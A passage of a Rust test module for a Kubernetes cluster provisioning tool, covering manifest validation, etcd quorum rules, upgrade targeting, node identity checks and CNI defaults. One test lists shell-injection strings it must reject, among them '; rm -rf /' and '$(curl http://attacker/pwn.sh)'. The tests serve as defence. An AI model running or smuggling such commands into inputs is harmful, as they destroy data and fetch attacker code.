            assert!(valid_cluster_name(ok), "{ok:?}");
        }
        assert!(check_cluster_name("../x").is_err());
    }

    fn etcd_host(ip: &str) -> HostSpec {
        HostSpec {
            ip: ip.into(),
            hostname: None,
        }
    }

    #[test]
    fn validate_rejects_etcd_external_without_hosts() {
        let spec = ClusterSpec {
            etcd: EtcdSpec {
                mode: "external".into(),
                hosts: vec![],
            },
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert!(format!("{err}").contains("etcd.hosts"));
    }

    #[test]
    fn validate_rejects_etcd_external_even_number_of_hosts() {
        let spec = ClusterSpec {
            etcd: EtcdSpec {
                mode: "external".into(),
                hosts: vec![etcd_host("10.0.1.1"), etcd_host("10.0.1.2")],
            },
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert!(format!("{err}").contains("ODD"));
    }

    #[test]
    fn validate_accepts_etcd_external_1_host() {
        let spec = ClusterSpec {
            etcd: EtcdSpec {
                mode: "external".into(),
                hosts: vec![etcd_host("10.0.1.1")],
            },
            ..spec_ssh_1cp()
        };
        assert!(validate(&spec).is_ok());
    }

    #[test]
    fn validate_accepts_etcd_external_3_hosts() {
        let spec = ClusterSpec {
            etcd: EtcdSpec {
                mode: "external".into(),
                hosts: vec![
                    etcd_host("10.0.1.1"),
                    etcd_host("10.0.1.2"),
                    etcd_host("10.0.1.3"),
                ],
            },
            ..spec_ssh_1cp()
        };
        assert!(validate(&spec).is_ok());
    }

    #[test]
    fn validate_rejects_unknown_etcd_mode() {
        let spec = ClusterSpec {
            etcd: EtcdSpec {
                mode: "esquisito".into(),
                hosts: vec![],
            },
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert!(format!("{err}").contains("stacked"));
        assert!(format!("{err}").contains("external"));
    }

    #[test]
    fn validate_rejects_etcd_external_outside_mode_ssh() {
        let spec = ClusterSpec {
            mode: "vm".into(),
            control_plane: NodesSpec {
                replicas: Some(1),
                hosts: vec![],
            },
            etcd: EtcdSpec {
                mode: "external".into(),
                hosts: vec![etcd_host("10.0.1.1")],
            },
            ..Default::default()
        };
        let err = validate(&spec).unwrap_err();
        assert!(format!("{err}").contains("mode 'ssh'") || format!("{err}").contains("mode: ssh"));
    }

    #[test]
    fn validate_requires_endpoint_with_multiple_control_planes() {
        let spec = ClusterSpec {
            control_plane: NodesSpec {
                replicas: None,
                hosts: vec![
                    HostSpec {
                        ip: "10.0.0.1".into(),
                        hostname: None,
                    },
                    HostSpec {
                        ip: "10.0.0.2".into(),
                        hostname: None,
                    },
                ],
            },
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert!(format!("{err}").contains("controlPlaneEndpoint"));
    }

    #[test]
    fn validate_accepts_1_control_plane_without_endpoint() {
        assert!(validate(&spec_ssh_1cp()).is_ok());
    }

    #[test]
    fn validate_rejects_empty_control_plane() {
        let spec = ClusterSpec {
            control_plane: NodesSpec::default(),
            ..spec_ssh_1cp()
        };
        assert!(validate(&spec).is_err());
    }

    #[test]
    fn cluster_spec_deserializes_from_full_yaml() {
        let yaml = "\
mode: ssh
ssh: { user: delonix, key: /home/delonix/.ssh/id_ed25519 }
etcd: { mode: stacked }
controlPlaneEndpoint: lb.exemplo.com
controlPlane:
  hosts:
    - { ip: 10.0.0.10, hostname: cp1 }
    - { ip: 10.0.0.11, hostname: cp2 }
workers:
  hosts:
    - { ip: 10.0.0.20, hostname: w1 }
k8sVersion: \"1.31\"
";
        let spec: ClusterSpec = serde_yaml::from_str(yaml).unwrap();
        assert_eq!(spec.control_plane.hosts.len(), 2);
        assert_eq!(spec.workers.hosts.len(), 1);
        assert_eq!(
            spec.control_plane_endpoint.as_deref(),
            Some("lb.exemplo.com")
        );
        assert_eq!(spec.pod_subnet, default_pod_subnet());
    }

    /// Each alias is one spelling OR the other: serde refuses both together
    /// («duplicate field»). The schema writes the same rule from
    /// `schema::NESTED_ALIASES`, and this is the engine's side of it.
    #[test]
    fn an_aliased_host_or_ssh_field_is_refused_under_both_spellings() {
        for one in ["ip: 10.0.0.1", "address: 10.0.0.1"] {
            assert!(serde_yaml::from_str::<HostSpec>(one).is_ok(), "{one}");
        }
        let both = serde_yaml::from_str::<HostSpec>("{ip: 10.0.0.1, address: 10.0.0.1}");
        assert!(both.is_err(), "{both:?}");
        for one in ["key: /k", "keyPath: /k"] {
            assert!(serde_yaml::from_str::<SshSpec>(one).is_ok(), "{one}");
        }
        let both = serde_yaml::from_str::<SshSpec>("{key: /k, keyPath: /k}");
        assert!(both.is_err(), "{both:?}");
    }

    /// The manual `Default` of `ClusterSpec` has to be indistinguishable from an
    /// empty manifest — if it diverges, the tests above start exercising a
    /// spec the parser would never produce.
    #[test]
    fn cluster_spec_default_equals_empty_yaml() {
        let spec: ClusterSpec = serde_yaml::from_str("{}").unwrap();
        let def = ClusterSpec::default();
        assert_eq!(spec.mode, def.mode);
        assert_eq!(spec.ssh.user, def.ssh.user);
        assert_eq!(spec.etcd.mode, def.etcd.mode);
        assert_eq!(spec.etcd.hosts.len(), def.etcd.hosts.len());
        assert_eq!(spec.pod_subnet, def.pod_subnet);
        assert_eq!(spec.service_subnet, def.service_subnet);
        assert_eq!(spec.cni, def.cni);
        assert_eq!(spec.kind.image, def.kind.image);
    }

    /// A manifest WITHOUT an `ssh:` block has to end up with the canonical user
    /// (`delonix`), not the empty string — regression of the derived `Default`.
    #[test]
    fn ssh_user_falls_back_to_default_when_ssh_block_is_omitted() {
        let spec: ClusterSpec = serde_yaml::from_str("mode: ssh").unwrap();
        assert_eq!(spec.ssh.user, "delonix");
    }

    fn upgrade_test_spec() -> ClusterSpec {
        serde_yaml::from_str(
            "\
mode: ssh
controlPlaneEndpoint: lb.example.com
controlPlane:
  hosts:
    - { ip: 10.0.0.10, hostname: cp1 }
    - { ip: 10.0.0.11, hostname: cp2 }
workers:
  hosts:
    - { ip: 10.0.0.20, hostname: w1 }
",
        )
        .unwrap()
    }

    /// `--node <leader>` is refused — the leader runs `kubeadm upgrade apply`
    /// (no `--node` at all), never `kubeadm upgrade node`. Silently accepting
    /// it would run the wrong verb against the right host.
    #[test]
    fn cluster_vms_go_where_this_host_can_reach_them() {
        use NodeBackend::*;
        assert_eq!(node_backend("cloud-hypervisor", false, true), Libvirt);
        assert_eq!(node_backend("cloud-hypervisor", false, false), Unreachable);
        // A backend the operator chose is refused, never replaced.
        assert_eq!(node_backend("cloud-hypervisor", true, true), Unreachable);
        assert_eq!(node_backend("libvirt", true, true), AsChosen);
        assert_eq!(node_backend("libvirt", false, false), Unreachable);
        assert_eq!(node_backend("proxmox", true, false), AsChosen);
    }

    #[test]
    fn a_kubernetes_version_is_read_from_what_each_tool_prints() {
        assert_eq!(parse_k8s_version("Kubernetes v1.36.8\n"), Some((1, 36, 8)));
        assert_eq!(parse_k8s_version("1.37.0"), Some((1, 37, 0)));
        assert_eq!(parse_k8s_version("v1.37.0-rc.1"), Some((1, 37, 0)));
        assert_eq!(parse_k8s_version("1.37"), None);
        assert_eq!(parse_k8s_version(""), None);
    }

    /// Asked before the node changes (#1787): the apt repository was moved
    /// first, for a downgrade and for a jump of three minors alike.
    #[test]
    fn an_upgrade_goes_forward_one_minor_at_a_time() {
        let from = (1, 36, 8);
        for ok in [(1, 36, 8), (1, 36, 9), (1, 37, 0)] {
            assert!(check_upgrade_step(from, ok).is_ok(), "{ok:?}");
        }
        let back = check_upgrade_step(from, (1, 35, 0))
            .unwrap_err()
            .to_string();
        assert!(back.contains("downgrade"), "{back}");
        let jump = check_upgrade_step(from, (1, 39, 0))
            .unwrap_err()
            .to_string();
        assert!(jump.contains("1.37"), "{jump}");
        assert!(check_upgrade_step(from, (2, 0, 0)).is_err());
    }

    #[test]
    fn the_node_is_drained_by_the_name_its_kubelet_has() {
        assert_eq!(node_name_of_user("system:node:kx-w1\n"), Some("kx-w1"));
        assert_eq!(node_name_of_user("system:admin"), None);
        assert_eq!(node_name_of_user("system:node:"), None);
        assert_eq!(node_name_of_user("system:node:--all"), None);
    }

    #[test]
    fn find_upgrade_target_refuses_the_leader() {
        let spec = upgrade_test_spec();
        let err = find_upgrade_target(&spec, "cp1").unwrap_err().to_string();
        assert!(err.contains("cp1"), "{err}");
        assert!(err.contains("omit --node"), "{err}");
    }

    /// The other control-plane and every worker ARE valid `--node` targets.
    #[test]
    fn find_upgrade_target_finds_another_control_plane_and_workers() {
        let spec = upgrade_test_spec();
        assert_eq!(find_upgrade_target(&spec, "cp2").unwrap().ip, "10.0.0.11");
        assert_eq!(find_upgrade_target(&spec, "w1").unwrap().ip, "10.0.0.20");
    }

    /// A name that matches nothing gets a clear error naming what DOES exist
    /// — never a bare "not found" that sends the reader guessing.
    #[test]
    fn find_upgrade_target_lists_the_available_names_when_it_fails() {
        let spec = upgrade_test_spec();
        let err = find_upgrade_target(&spec, "ghost").unwrap_err().to_string();
        assert!(err.contains("cp2"), "{err}");
        assert!(err.contains("w1"), "{err}");
    }

    fn cluster_doc(name: &str) -> ManifestDoc {
        serde_yaml::from_str(&format!(
            "apiVersion: delonix.io/v1\nkind: KubernetesCluster\nmetadata: {{ name: {name} }}\nspec: {{ mode: ssh }}\n"
        ))
        .unwrap()
    }

    #[test]
    fn single_cluster_doc_refuses_zero_or_several() {
        assert!(single_cluster_doc(&[]).is_err());
        let docs = vec![cluster_doc("a"), cluster_doc("b")];
        let err = single_cluster_doc(&docs).unwrap_err().to_string();
        assert!(err.contains("one cluster at a time"), "{err}");
    }

    #[test]
    fn single_cluster_doc_accepts_exactly_one() {
        let docs = vec![cluster_doc("only")];
        let (doc, _spec) = single_cluster_doc(&docs).unwrap();
        assert_eq!(doc.metadata.name, "only");
    }

    /// `valid_cidr` is a parser now, and these are the exact strings the audit
    /// named as passing it.
    ///
    /// The old one was a character-set check — digits, `.` and `/` — which is
    /// a real shell-injection defence and was never the problem. The problem
    /// was that it answered a different question from the one its own error
    /// message asked («CIDR format expected»), so a manifest with
    /// `podSubnet: "1"` was accepted here and failed later, on a host, from
    /// kubeadm, after machines existed.
    #[test]
    fn valid_cidr_rejects_everything_the_audit_found_it_accepting() {
        for bad in [
            "1",
            "1.2.3.4",
            "....///",
            "10.244.0.0/99",
            "10.244.0.0/",
            "/16",
            "256.0.0.0/8",
        ] {
            assert!(!valid_cidr(bad), "{bad:?} is not a CIDR");
        }
        for good in [
            "10.244.0.0/16",
            "10.96.0.0/12",
            "0.0.0.0/0",
            "192.168.1.0/24",
        ] {
            assert!(valid_cidr(good), "{good:?} is a CIDR");
        }
        // The shell-injection defence it was written for, unchanged.
        for evil in [
            "10.244.0.0/16; rm -rf /",
            "$(curl http://attacker/pwn.sh)",
            "`whoami`",
            "10.244.0.0/16 && reboot",
            "",
        ] {
            assert!(!valid_cidr(evil), "{evil:?} must stay rejected");
        }
        // IPv6 stays rejected, as the charset already rejected it. A real
        // limit of this engine's cluster CIDRs, stated rather than discovered.
        assert!(!valid_cidr("fd00::/48"));
    }

    /// An even number of control planes above one is refused — with the
    /// DEFAULT etcd mode, which is the whole finding.
    ///
    /// Stacked etcd makes every control plane an etcd member, so an even
    /// count is an even-sized etcd cluster: it tolerates exactly as many
    /// failures as the odd count below it, at the price of one more machine
    /// and a larger quorum to keep alive. At 2 that tolerance is zero, and so
    /// strictly worse than the single node the second machine was meant to
    /// improve on. The parity rule already existed 40 lines away for
    /// `etcd.hosts`; it had simply never been applied to the case where the
    /// members are implied by a count instead of written down as hosts.
    #[test]
    fn an_even_number_of_stacked_control_planes_is_refused() {
        let spec_with = |replicas: u32, etcd_mode: &str| ClusterSpec {
            mode: "vm".to_string(),
            control_plane: NodesSpec {
                replicas: Some(replicas),
                hosts: vec![],
            },
            control_plane_endpoint: Some("10.0.0.9:6443".to_string()),
            etcd: EtcdSpec {
                mode: etcd_mode.to_string(),
                ..Default::default()
            },
            ..Default::default()
        };
        // (count, quorum, failures it tolerates, the odd count that tolerates
        // the same). Written out, because the arithmetic in the message is the
        // argument: an earlier version said «ZERO failures» for every even
        // count, which is true of 2 and false of 4.
        for (even, quorum, tolerates, same_as) in [(2u32, 2, 0, 1), (4, 3, 1, 3)] {
            let err = validate(&spec_with(even, "stacked")).expect_err("must refuse");
            let text = err.to_string();
            for expected in [
                "stacked etcd".to_string(),
                format!("quorum {quorum}"),
                format!("tolerate {tolerates} failure(s)"),
                format!("as many as {same_as} would"),
            ] {
                assert!(
                    text.contains(&expected),
                    "the refusal for {even} must say {expected:?}: {text}"
                );
            }
        }
        for odd in [1u32, 3, 5] {
            // Odd is fine, and 1 stays fine: dev/test with no HA is a
            // supported shape, not a mistake.
            assert!(
                validate(&spec_with(odd, "stacked")).is_ok(),
                "{odd} control planes must be accepted"
            );
        }
    }

    /// The rule is keyed on STACKED etcd, and this is what makes that
    /// load-bearing: with an external etcd cluster the control planes hold no
    /// quorum of their own, so two of them are a perfectly good HA pair and
    /// refusing them would be inventing a rule Kubernetes does not have.
    /// The B7 refusal, driven from the YAML a user actually writes.
    ///
    /// `validate` is reached from the CLI only through `cluster apply` and
    /// `cluster upgrade`, both of which go on to touch machines; so the
    /// end-to-end measurement is made here instead, over the REAL loader —
    /// `manifest::load_str` + `single_cluster_doc` + `validate` — which is
    /// every step `apply_one` takes before it dispatches on the mode. A
    /// struct-literal fixture cannot show that `etcd:` with no `mode:` key
    /// defaults to `stacked`, and that default is half of this finding: the
    /// manifest that trips the rule is the one that says nothing about etcd.
    #[test]
    fn the_even_control_plane_refusal_from_the_manifest_a_user_writes() {
        // Flush-left raw strings, because YAML is indentation and a `\`
        // line continuation eats the indentation of the line after it — which
        // is how the first draft of this fixture produced a manifest that
        // would not parse.
        let manifest = |name: &str, cps: &[&str], etcd: &str| {
            let hosts: String = cps
                .iter()
                .map(|a| format!("      - address: {a}\n"))
                .collect();
            format!(
                r#"apiVersion: cluster.delonix.io/v1beta1
kind: KubernetesCluster
metadata:
  name: {name}
spec:
  mode: ssh
  k8sVersion: "1.34"
  podSubnet: 10.244.0.0/16
  serviceSubnet: 10.96.0.0/12
  cni: none
  controlPlaneEndpoint: "k8s-api.example.com:6443"
  controlPlane:
    hosts:
{hosts}  workers:
    hosts:
      - address: 10.0.0.21
  ssh:
    user: delonix
    keyPath: ~/.ssh/id_ed25519
{etcd}"#
            )
        };
        let verdict = |text: &str| -> std::result::Result<(), String> {
            let docs = manifest::load_str(text, "b7.yaml").expect("the manifest parses");
            let (_, spec) = single_cluster_doc(&docs).expect("one cluster document");
            validate(&spec).map_err(|e| e.to_string())
        };

        let stacked = "  etcd:\n    mode: stacked\n";
        let silent = ""; // no `etcd:` at all — the default, and the real case
        let external = r#"  etcd:
    mode: external
    hosts:
      - address: 10.0.0.31
      - address: 10.0.0.32
      - address: 10.0.0.33
"#;

        // 1 — accepted: dev/test, no HA claimed.
        assert!(verdict(&manifest("um", &["10.0.0.11"], silent)).is_ok());
        // 2 — REFUSED, both when etcd is named and when it is left out.
        for (what, etcd) in [("named", stacked), ("defaulted", silent)] {
            let err = verdict(&manifest("par", &["10.0.0.11", "10.0.0.12"], etcd)).unwrap_err();
            assert!(
                err.contains("quorum 2") && err.contains("tolerate 0 failure"),
                "2 control planes with {what} stacked etcd must be refused, got: {err}"
            );
        }
        // 3 — accepted.
        assert!(verdict(&manifest(
            "tres",
            &["10.0.0.11", "10.0.0.12", "10.0.0.13"],
            silent
        ))
        .is_ok());
        // 4 — REFUSED, and the message names the quorum THIS count gives, not
        // a constant: 4 members, quorum 3.
        let err = verdict(&manifest(
            "quatro",
            &["10.0.0.11", "10.0.0.12", "10.0.0.13", "10.0.0.14"],
            silent,
        ))
        .unwrap_err();
        // And the tolerance is the one THIS count really has. The first
        // version of this message said «tolerate ZERO failures» for every even
        // count, which is true of 2 and false of 4: four members with quorum 3
        // tolerate ONE. Found by rendering the message and reading it, not by
        // any test — so the test now pins the arithmetic for a count where the
        // wrong answer and the right one differ.
        assert!(
            err.contains("4 nodes")
                && err.contains("quorum 3")
                && err.contains("tolerate 1 failure(s)")
                && err.contains("as many as 3 would"),
            "{err}"
        );
        // 2 with a 3-member external etcd — accepted: the control planes are
        // not the etcd members, so the parity that matters is the hosts', and
        // that rule already existed.
        assert!(verdict(&manifest(
            "par-externo",
            &["10.0.0.11", "10.0.0.12"],
            external
        ))
        .is_ok());
    }

    #[test]
    fn two_control_planes_are_fine_when_etcd_is_external() {
        let spec = ClusterSpec {
            mode: "ssh".to_string(),
            control_plane: NodesSpec {
                replicas: None,
                hosts: vec![host("cp1"), host("cp2")],
            },
            control_plane_endpoint: Some("10.0.0.9:6443".to_string()),
            etcd: EtcdSpec {
                mode: "external".to_string(),
                hosts: vec![host("e1"), host("e2"), host("e3")],
            },
            ..Default::default()
        };
        assert!(
            validate(&spec).is_ok(),
            "{:?}",
            validate(&spec).err().map(|e| e.to_string())
        );
    }

    fn ident(hostname: &str, macs: &[&str], uuid: &str) -> NodeIdentity {
        NodeIdentity {
            hostname: hostname.to_string(),
            macs: macs.iter().map(|m| m.to_string()).collect(),
            product_uuid: uuid.to_string(),
        }
    }

    /// The node's own report, parsed.
    #[test]
    fn a_nodes_identity_is_read_out_of_its_own_report() {
        let id = parse_node_identity(
            "Welcome to Ubuntu 24.04 LTS\n\
             hostname=cp1\n\
             mac=52:54:00:AB:CD:01\n\
             mac=00:00:00:00:00:00\n\
             mac=\n\
             product_uuid=9e8b2388-6f50-4509-aa53-4c848d479677\n",
        );
        assert_eq!(id.hostname, "cp1");
        // Lower-cased, so two nodes reporting the same address in different
        // case are the duplicate they are.
        assert_eq!(id.macs, vec!["52:54:00:ab:cd:01".to_string()]);
        assert_eq!(id.product_uuid, "9e8b2388-6f50-4509-aa53-4c848d479677");
        // An all-zero address is what an interface without a real one reports,
        // and two nodes both reporting it are not two nodes sharing an
        // identity — dropping it here is what stops every pair of nodes from
        // looking like a collision.
        let zeros = parse_node_identity("hostname=w1\nmac=00:00:00:00:00:00\nproduct_uuid=\n");
        assert!(zeros.macs.is_empty(), "{:?}", zeros.macs);
        assert!(zeros.product_uuid.is_empty());
    }

    /// Each of the three dimensions refuses on its own, and the message says
    /// WHICH — they have different causes and different fixes.
    #[test]
    fn each_shared_identity_is_refused_and_named() {
        for (what, nodes) in [
            (
                "hostname",
                vec![
                    (
                        "cp1".to_string(),
                        ident("node", &["aa:00:00:00:00:01"], "u1"),
                    ),
                    (
                        "cp2".to_string(),
                        ident("node", &["aa:00:00:00:00:02"], "u2"),
                    ),
                ],
            ),
            (
                "product_uuid",
                vec![
                    (
                        "cp1".to_string(),
                        ident("a", &["aa:00:00:00:00:01"], "same"),
                    ),
                    (
                        "cp2".to_string(),
                        ident("b", &["aa:00:00:00:00:02"], "same"),
                    ),
                ],
            ),
            (
                "MAC",
                vec![
                    ("cp1".to_string(), ident("a", &["aa:00:00:00:00:09"], "u1")),
                    ("cp2".to_string(), ident("b", &["aa:00:00:00:00:09"], "u2")),
                ],
            ),
        ] {
            let (_, verdict) = check_distinct_node_identities(&nodes);
            let text = verdict
                .expect_err("a shared identity must be refused")
                .to_string();
            assert!(
                text.contains(what),
                "the refusal must name the dimension that collided ({what}): {text}"
            );
            assert!(
                text.contains("cp1") && text.contains("cp2"),
                "and the nodes: {text}"
            );
        }
    }

    /// A set the engine CAN tell apart is accepted — the three distinct
    /// libvirt UUIDs of a real 3+1 delonix cluster, measured on 2026-12-05.
    #[test]
    fn distinct_nodes_are_accepted_and_nothing_is_reported_unmeasured() {
        let nodes = vec![
            (
                "cp1".to_string(),
                ident(
                    "cp1",
                    &["52:54:00:00:00:01"],
                    "9e8b2388-6f50-4509-aa53-4c848d479677",
                ),
            ),
            (
                "cp2".to_string(),
                ident(
                    "cp2",
                    &["52:54:00:00:00:02"],
                    "9d5b6044-c1e9-4b74-8c86-9b4887bcd070",
                ),
            ),
            (
                "w1".to_string(),
                ident(
                    "w1",
                    &["52:54:00:00:00:03"],
                    "f220df8d-47ab-445e-8ef3-f084c1c2c6f5",
                ),
            ),
        ];
        let (unmeasured, verdict) = check_distinct_node_identities(&nodes);
        assert!(
            verdict.is_ok(),
            "{:?}",
            verdict.err().map(|e| e.to_string())
        );
        assert!(unmeasured.is_empty(), "{unmeasured:?}");
    }

    /// «I could not measure this» is NOT «these two are the same».
    ///
    /// `product_uuid` is mode 0400 root-only, and a node that will not give it
    /// up reports nothing. Two such nodes both report nothing — and reading
    /// that as a shared value would refuse working clusters for a file
    /// permission. It is reported as unverified instead, by name, because a
    /// check that stays quiet about what it did not measure is trusted for a
    /// guarantee it never gave.
    #[test]
    fn an_unmeasurable_identity_is_reported_not_treated_as_a_duplicate() {
        let nodes = vec![
            ("cp1".to_string(), ident("cp1", &["52:54:00:00:00:01"], "")),
            ("w1".to_string(), ident("w1", &["52:54:00:00:00:02"], "")),
        ];
        let (unmeasured, verdict) = check_distinct_node_identities(&nodes);
        assert!(
            verdict.is_ok(),
            "two unreadable uuids are not a duplicate: {:?}",
            verdict.err().map(|e| e.to_string())
        );
        assert_eq!(
            unmeasured,
            vec![
                "cp1: product_uuid".to_string(),
                "w1: product_uuid".to_string()
            ],
            "and both must be named as unverified"
        );
        // A node with no physical interface at all is the same kind of gap.
        let (gaps, ok) = check_distinct_node_identities(&[("x".to_string(), ident("x", &[], "u"))]);
        assert!(ok.is_ok());
        assert_eq!(gaps, vec!["x: MAC of a physical interface".to_string()]);
    }

    // --- #799: the pod network of a multi-node kubeadm cluster ---------------

    fn host(ip: &str) -> HostSpec {
        HostSpec {
            ip: ip.into(),
            hostname: None,
        }
    }

    /// One control-plane and one worker over SSH, with the given `cni`.
    fn spec_ssh_cp_and_worker(cni: &str) -> ClusterSpec {
        ClusterSpec {
            workers: NodesSpec {
                replicas: None,
                hosts: vec![host("10.0.0.2")],
            },
            cni: cni.into(),
            ..spec_ssh_1cp()
        }
    }

    /// The measured failure of #799 — two nodes, `cni: default`, every node
    /// `NotReady` after a bootstrap that said «ready» — is closed now by the
    /// engine RESOLVING `default` to Cilium (the HA default cross-node pod
    /// network) instead of refusing it (ADR-0078 amended). No opt-in needed:
    /// the engine stands behind its own default.
    #[test]
    fn a_multi_node_kubeadm_cluster_resolves_default_to_cilium() {
        let spec = spec_ssh_cp_and_worker("default");
        assert!(validate(&spec).is_ok(), "the old DX-6701 refusal is gone");
        assert!(!installs_default_cni(&spec), "not the node-local bridge");
        assert!(installs_profile(&spec), "takes the cross-node profile path");
        assert_eq!(effective_cni_name(&spec), "cilium");
        // The plan announces the cilium step and the readiness wait, by the
        // resolved name — not the «default» the operator wrote.
        let plan = bootstrap_plan(&spec, true);
        let installing =
            super::super::po::tf("Installing the {cni} pod network", &[("cni", "cilium")]);
        assert!(plan.contains(&installing), "{plan:?}");
    }

    /// `mode: vm` counts REPLICAS, not hosts, for the engine's default
    /// selection: a multi-node vm cluster with `cni: default` resolves to
    /// Cilium before `apply_vm` creates its first VM, and a one-node one keeps
    /// the node-local bridge.
    #[test]
    fn a_vm_mode_cluster_counts_replicas_for_default_resolution() {
        let spec = ClusterSpec {
            mode: "vm".into(),
            control_plane: NodesSpec {
                replicas: Some(1),
                hosts: vec![],
            },
            workers: NodesSpec {
                replicas: Some(2),
                hosts: vec![],
            },
            ..Default::default()
        };
        assert!(validate(&spec).is_ok());
        assert!(installs_profile(&spec));
        assert_eq!(effective_cni_name(&spec), "cilium");
        let one = ClusterSpec {
            workers: NodesSpec::default(),
            ..spec
        };
        assert!(validate(&one).is_ok(), "one node keeps the default bridge");
        assert!(installs_default_cni(&one));
    }

    /// REGRESSION, found live with 3 VMs cloned from `k8s-golden`: the image
    /// shipped a non-empty `/etc/machine-id`, every clone derived the same
    /// systemd DHCP client identifier from it, and dnsmasq — which keys leases
    /// by that identifier — gave three distinct MACs ONE migrating lease. All
    /// three nodes resolved to 192.168.122.176, so host prep opened three
    /// sessions to one machine and they raced on the shared remote temp paths,
    /// surfacing as `mv: cannot stat '/tmp/delonix-cri'`. The refusal has to
    /// come first, and has to name the cause.
    #[test]
    fn nodes_sharing_one_address_are_refused_naming_the_cause() {
        let shared = "192.168.122.176";
        let err = check_distinct_node_addresses(&[
            ("lab-cp1", shared),
            ("lab-w1", shared),
            ("lab-w2", shared),
        ])
        .unwrap_err();

        assert_eq!(err.number(), 6702, "{err}");
        let msg = err.to_string();
        // The three colliding nodes and the address are all named: the operator
        // must not have to guess WHICH hosts collided.
        for node in ["lab-cp1", "lab-w1", "lab-w2", shared] {
            assert!(msg.contains(node), "{node} missing from: {msg}");
        }
        // ...and so is the real cause, instead of the downstream `mv` noise.
        assert!(
            msg.contains("/etc/machine-id"),
            "the diagnostic must name the baked-in identity: {msg}"
        );
    }

    #[test]
    fn nodes_with_distinct_addresses_are_accepted() {
        assert!(check_distinct_node_addresses(&[
            ("lab-cp1", "192.168.122.10"),
            ("lab-w1", "192.168.122.11"),
            ("lab-w2", "192.168.122.12"),
        ])
        .is_ok());
        // A one-node cluster, and the empty case, cannot collide.
        assert!(check_distinct_node_addresses(&[("solo", "192.168.122.10")]).is_ok());
        assert!(check_distinct_node_addresses(&[]).is_ok());
    }

    /// Only the colliding group is reported — a cluster where two of five
    /// nodes share a lease must not drag the three healthy ones into the
    /// message, or the operator cannot tell which machines to look at.
    #[test]
    fn only_the_colliding_group_reaches_the_diagnostic() {
        let err = check_distinct_node_addresses(&[
            ("lab-cp1", "192.168.122.10"),
            ("lab-w1", "192.168.122.176"),
            ("lab-w2", "192.168.122.176"),
            ("lab-etcd1", "192.168.122.12"),
        ])
        .unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("lab-w1") && msg.contains("lab-w2"), "{msg}");
        assert!(
            !msg.contains("lab-cp1") && !msg.contains("lab-etcd1"),
            "healthy nodes must stay out of the message: {msg}"
        );
    }

    /// `none` is the operator saying they bring their own CNI: accepted at any
    /// size, and the bootstrap neither installs one nor waits for `Ready`.
    #[test]
    fn cni_none_is_accepted_for_any_size_and_never_waited_on() {
        let spec = spec_ssh_cp_and_worker("none");
        assert!(validate(&spec).is_ok());
        assert!(!installs_default_cni(&spec));
        assert!(!waits_for_ready(&spec, true));
        let plan = bootstrap_plan(&spec, true);
        let waiting = super::super::po::t("Waiting for all nodes to be Ready");
        let installing = super::super::po::t("Installing the default CNI (bridge, single node)");
        assert!(!plan.iter().any(|l| l == waiting), "{plan:?}");
        assert!(!plan.iter().any(|l| l == installing), "{plan:?}");
    }

    /// The kubectl command table: what is let through after `--name`, and
    /// what is recognised as a verb typed in the name slot.
    #[test]
    fn kubectl_commands_are_recognised_and_cluster_names_are_not() {
        for v in [
            "get",
            "describe",
            "logs",
            "exec",
            "apply",
            "delete",
            "drain",
            "top",
            "api-resources",
            "cluster-info",
            "port-forward",
            "kustomize",
            "events",
        ] {
            assert!(is_kubectl_command(v), "{v}");
        }
        // A real cluster name is not mistaken for a verb, and neither is the
        // `delonix cluster ls` that reached kubectl as a plugin.
        for n in ["d7cil", "prod", "mbandi-saurimo-32", "gdg", "ls", "start"] {
            assert!(!is_kubectl_command(n), "{n}");
        }
    }

    /// `--name gdg ls`: `ls` is ours, so the refusal names our command.
    /// `--name gdg frobnicate` is nobody's, so it names `kubectl help`.
    #[test]
    fn a_cluster_subcommand_after_name_is_sent_back_to_cluster() {
        let ours = not_a_kubectl_command("gdg", "ls").to_string();
        assert!(ours.contains("`delonix cluster ls`"), "{ours}");
        // A subcommand that takes `--name` gets the cluster carried over.
        let start = not_a_kubectl_command("gdg", "start").to_string();
        assert!(
            start.contains("`delonix cluster start --name gdg`"),
            "{start}"
        );
        let nobody = not_a_kubectl_command("gdg", "frobnicate").to_string();
        assert!(nobody.contains("kubectl help"), "{nobody}");
        // Built, not written: a literal would be a dead command to the gate
        // that reads the sources for them.
        let ours_spelling = format!("`delonix cluster {}`", "frobnicate");
        assert!(!nobody.contains(&ours_spelling), "{nobody}");
        // The table is clap's own: the subcommands that exist are in it.
        let names = cluster_subcommand_names();
        for s in ["ls", "start", "stop", "health", "apply"] {
            assert!(names.iter().any(|n| n == s), "{s}: {names:?}");
        }
    }

    /// The removed positional form is answered with the `--name` spelling of
    /// the very command typed, not a generic usage line.
    #[test]
    fn the_positional_form_is_refused_with_its_name_spelling() {
        let args: Vec<String> = ["gdg", "get", "pods"].map(String::from).to_vec();
        let msg = refuse_positional(&args).to_string();
        assert!(
            msg.contains("`delonix cluster --name gdg get pods`"),
            "{msg}"
        );
        // A kubectl verb first is a missing `--name`, never a cluster called
        // `describe`.
        let verb: Vec<String> = ["describe", "x"].map(String::from).to_vec();
        let msg = refuse_positional(&verb).to_string();
        assert!(
            msg.contains("`delonix cluster --name <cluster> describe x`"),
            "{msg}"
        );
        assert!(!msg.contains("--name describe"), "{msg}");
        let typo = refuse_positional(&["lss".to_string()]).to_string();
        assert!(
            typo.contains("'lss' is not a `delonix cluster` subcommand"),
            "{typo}"
        );
    }

    /// Kind mode is not refused: there `default` is kindnet, which routes
    /// between nodes.
    #[test]
    fn kind_mode_keeps_the_default_cni_with_several_nodes() {
        let spec = ClusterSpec {
            mode: "kind".into(),
            control_plane: NodesSpec {
                replicas: Some(1),
                hosts: vec![],
            },
            workers: NodesSpec {
                replicas: Some(3),
                hosts: vec![],
            },
            ..Default::default()
        };
        assert!(validate(&spec).is_ok());
    }

    /// REGRESSION, found by the first real two-node run: the engine passed
    /// `--kubernetes-version=v{spec.k8sVersion}` verbatim, kubeadm demands a
    /// full semver there, and every shipped example uses major.minor — so
    /// every documented invocation of this path died at `kubeadm init`, after
    /// the VMs existed and the hosts were prepared.
    #[test]
    fn a_minor_k8s_version_is_resolved_from_the_node_never_invented() {
        // `v1.34` is still never passed: kubeadm answers «"v1.34" doesn't
        // match patterns for neither semantic version nor labels».
        assert_ne!(
